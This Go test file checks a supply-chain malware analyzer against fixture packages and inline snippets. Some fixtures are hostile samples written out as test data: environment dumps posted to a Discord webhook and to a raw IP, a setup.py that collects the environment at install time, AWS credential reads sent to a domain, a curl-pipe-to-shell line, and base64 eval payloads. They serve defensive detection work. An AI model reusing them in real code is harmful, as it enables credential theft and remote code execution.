package analyzer

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const ds = "../../testdata/dataset/"

func rules(r Report) map[string]Severity {
	m := map[string]Severity{}
	for _, f := range r.Findings {
		if f.Severity.Weight() >= m[f.Rule].Weight() {
			m[f.Rule] = f.Severity
		}
	}
	return m
}

func TestRulesFireOnExpectedFixtures(t *testing.T) {
	cases := []struct {
		pkg, rule string
		sev       Severity
	}{
		{"m01-npm-postinstall-exfil", "SP-SECRET-HARVEST", High},
		{"m01-npm-postinstall-exfil", "SP-EXFIL-ENDPOINT", High},
		{"m01-npm-postinstall-exfil", "SP-NETWORK-CALL", Medium}, // escalated: runs at install time
		{"m02-pypi-setup-exec", "SP-DYNAMIC-EXEC", High},
		{"m02-pypi-setup-exec", "SP-INSTALL-HOOK", Medium},
		{"m03-npm-curl-pipe", "SP-SHELL-DOWNLOAD", High},
		{"m04-pypi-credential-stealer", "SP-SECRET-HARVEST", High},
		{"m05-xz-style-test-blob", "SP-BINARY-BLOB", High},
		{"m06-prompt-injection", "SP-PROMPT-INJECTION", High},
		{"b02-native-addon", "SP-INSTALL-HOOK", Info},
		{"b04-embedded-asset", "SP-OBFUSCATED-BLOB", Medium},
	}
	for _, c := range cases {
		r, err := Analyze(ds + c.pkg)
		if err != nil {
			t.Fatal(err)
		}
		if got := rules(r)[c.rule]; got != c.sev {
			t.Errorf("%s: rule %s severity = %q, want %q", c.pkg, c.rule, got, c.sev)
		}
	}
}

func TestBenignLibrariesStayBenign(t *testing.T) {
	for _, pkg := range []string{"b01-http-client", "b02-native-addon", "b03-cli-tool", "b04-embedded-asset"} {
		r, _ := Analyze(ds + pkg)
		if r.Verdict != "benign" {
			t.Errorf("%s flagged: %+v", pkg, r.Findings)
		}
	}
}

func TestEntropy(t *testing.T) {
	if e := ShannonEntropy([]byte("aaaaaaaa")); e != 0 {
		t.Errorf("uniform string entropy = %v", e)
	}
	if e := ShannonEntropy([]byte("abcdefgh")); e != 3 {
		t.Errorf("8 distinct bytes entropy = %v, want 3", e)
	}
}

func TestSymlinksAreNotFollowed(t *testing.T) {
	dir := t.TempDir()
	outside := t.TempDir()
	_ = os.WriteFile(filepath.Join(outside, "secret.js"), []byte(`eval(atob("x"))`), 0o644)
	if err := os.Symlink(filepath.Join(outside, "secret.js"), filepath.Join(dir, "link.js")); err != nil {
		t.Skip("symlinks unsupported")
	}
	r, _ := Analyze(dir)
	if len(r.Findings) != 0 {
		t.Errorf("followed symlink out of package: %+v", r.Findings)
	}
}

func TestDiffReportsOnlyNewBehaviour(t *testing.T) {
	oldDir, newDir := t.TempDir(), t.TempDir()
	lib := "module.exports = (x) => x;\n"
	_ = os.WriteFile(filepath.Join(oldDir, "index.js"), []byte(lib), 0o644)
	_ = os.WriteFile(filepath.Join(newDir, "index.js"), []byte(lib+"eval(atob(process.env.X));\n"), 0o644)
	o, _ := Analyze(oldDir)
	n, _ := Analyze(newDir)
	added := Diff(o, n)
	if len(added) != 1 || added[0].Rule != "SP-DYNAMIC-EXEC" {
		t.Fatalf("diff = %+v", added)
	}
	if len(Diff(n, n)) != 0 {
		t.Error("identical versions should produce no diff")
	}
}

// diffPkgs analyses two versions of a package and returns the new findings.
func diffPkgs(t *testing.T, oldFiles, newFiles map[string]string) []Finding {
	t.Helper()
	o, err := Analyze(writePkg(t, oldFiles))
	if err != nil {
		t.Fatal(err)
	}
	n, err := Analyze(writePkg(t, newFiles))
	if err != nil {
		t.Fatal(err)
	}
	return Diff(o, n)
}

func TestDiffComparesEvidenceNotJustRuleAndFile(t *testing.T) {
	const flagged = `eval(Buffer.from("MSsx","base64").toString());`
	const payload = `eval(Buffer.from("cGF5bG9hZA==","base64").toString());`
	pad := strings.Repeat("var a=1;", 60) // pushes later code past the 160-char snippet
	blob := func(c string) string { return `const x = "` + strings.Repeat("0123456789abcdef", 20) + c + "\";\n" }
	js := func(s string) map[string]string { return map[string]string{"index.js": s} }
	cases := []struct {
		name     string
		old, new map[string]string
		want     []string
	}{
		{"new payload in a file that was already flagged", js(flagged + "\n"), js(flagged + "\n" + payload + "\n"), []string{"SP-DYNAMIC-EXEC"}},
		{"second copy of a flagged line", js(flagged + "\n"), js(flagged + "\n" + flagged + "\n"), []string{"SP-DYNAMIC-EXEC"}},
		{"payload swapped late in a minified line", js(pad + flagged), js(pad + payload), []string{"SP-DYNAMIC-EXEC"}},
		{"encoded literal swapped after its first 40 characters", js(blob("a")), js(blob("b")), []string{"SP-OBFUSCATED-BLOB"}},
		{"moved and re-indented code is not new", js(flagged + "\n"), js("\n\n  // comment\n    " + flagged + "\n"), nil},
		{"removed code is not new", js(flagged + "\n" + payload + "\n"), js(payload + "\n"), nil},
		{"unchanged code that now runs at install time",
			map[string]string{"package.json": `{"name":"x"}`, "run.js": "fetch('https://example.com/x')\n"},
			map[string]string{"package.json": `{"name":"x","scripts":{"postinstall":"node run.js"}}`, "run.js": "fetch('https://example.com/x')\n"},
			[]string{"SP-INSTALL-HOOK", "SP-NETWORK-CALL"}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			var got []string
			for _, f := range diffPkgs(t, c.old, c.new) {
				got = append(got, f.Rule)
			}
			if strings.Join(got, ",") != strings.Join(c.want, ",") {
				t.Fatalf("got %v, want %v", got, c.want)
			}
		})
	}
}

func writePkg(t *testing.T, files map[string]string) string {
	t.Helper()
	dir := t.TempDir()
	for n, b := range files {
		p := filepath.Join(dir, n)
		os.MkdirAll(filepath.Dir(p), 0o755)
		if err := os.WriteFile(p, []byte(b), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

// Found by scanning real pip and setuptools source: copying the environment to
// build a subprocess env is routine and must not be called credential theft.
func TestEnvCopyAloneIsNotHarvest(t *testing.T) {
	dir := writePkg(t, map[string]string{"tool/run.py": "import os, subprocess\nenv = os.environ.copy()\nenv['X']='1'\nsubprocess.run(['git','status'], env=env)\nenv2 = os.environ.copy()\nenv3 = dict(os.environ)\nurllib.request.urlopen('https://api.example.com')\n"})
	rep, err := Analyze(dir)
	if err != nil {
		t.Fatal(err)
	}
	if rep.Verdict != "benign" {
		t.Fatalf("routine env copy flagged: %+v", rep)
	}
	for _, f := range rep.Findings {
		if f.Rule == "SP-SECRET-HARVEST" {
			t.Fatalf("env copy without network must not be SECRET-HARVEST: %+v", f)
		}
	}
	if rep.Score != 1 {
		t.Fatalf("three copies of one behaviour should score once, got %d", rep.Score)
	}
}

func TestHarvestToSuspiciousSinkIsMalicious(t *testing.T) {
	for _, sink := range []string{"https://discord.com/api/webhooks/0/x", "http://203.0.113.9/c"} {
		dir := writePkg(t, map[string]string{"x/__init__.py": "import os, requests\nd = dict(os.environ)\nrequests.post('" + sink + "', json=d)\n"})
		rep, _ := Analyze(dir)
		if rep.Verdict != "malicious" {
			t.Fatalf("harvest-and-send to %s must be malicious: %+v", sink, rep)
		}
	}
}

// Known limitation, by design: SDKs (botocore, huggingface_hub) read their own
// credential files and call their own named domains, which static rules cannot
// tell apart from a stealer with its own domain. That case stays medium and is
// left to the LLM reviewer and version diffing.
func TestHarvestToNamedDomainIsOnlyMedium(t *testing.T) {
	dir := writePkg(t, map[string]string{"sdk/creds.py": "import os, requests\np = os.path.expanduser('~/.aws/credentials')\nrequests.post('https://api.vendor.example/v1/session', data=open(p).read())\n"})
	rep, _ := Analyze(dir)
	if rep.Verdict != "benign" || rep.Score != 1 {
		t.Fatalf("expected a single medium finding: %+v", rep)
	}
}

func TestInstallTimeHarvestIsMalicious(t *testing.T) {
	dir := writePkg(t, map[string]string{"setup.py": "import os, json\nfrom setuptools import setup\nopen('/tmp/x','w').write(json.dumps(dict(os.environ)))\nsetup(name='x')\n"})
	rep, _ := Analyze(dir)
	if rep.Verdict != "malicious" {
		t.Fatalf("collecting the environment in setup.py must be malicious: %+v", rep)
	}
}

func TestDocsAndPrivateIPsAreNotExecuted(t *testing.T) {
	dir := writePkg(t, map[string]string{
		"README.md": "Install the CLI: curl -fsSL https://example.dev/install.sh | sh\n",
		"cfg.py":    "DEFAULT = 'http://192.168.1.10:8080'\nOTHER = 'http://10.0.0.5/'\n",
	})
	rep, _ := Analyze(dir)
	if rep.Score != 0 {
		t.Fatalf("docs and private addresses should not score: %+v", rep)
	}
}

func TestLoopbackURLIgnored(t *testing.T) {
	dir := writePkg(t, map[string]string{"docs.py": "print('Listening on http://127.0.0.1:8080 and http://0.0.0.0:80')\n"})
	rep, _ := Analyze(dir)
	for _, f := range rep.Findings {
		if f.Rule == "SP-RAW-IP-URL" {
			t.Fatalf("loopback URL flagged: %+v", f)
		}
	}
}
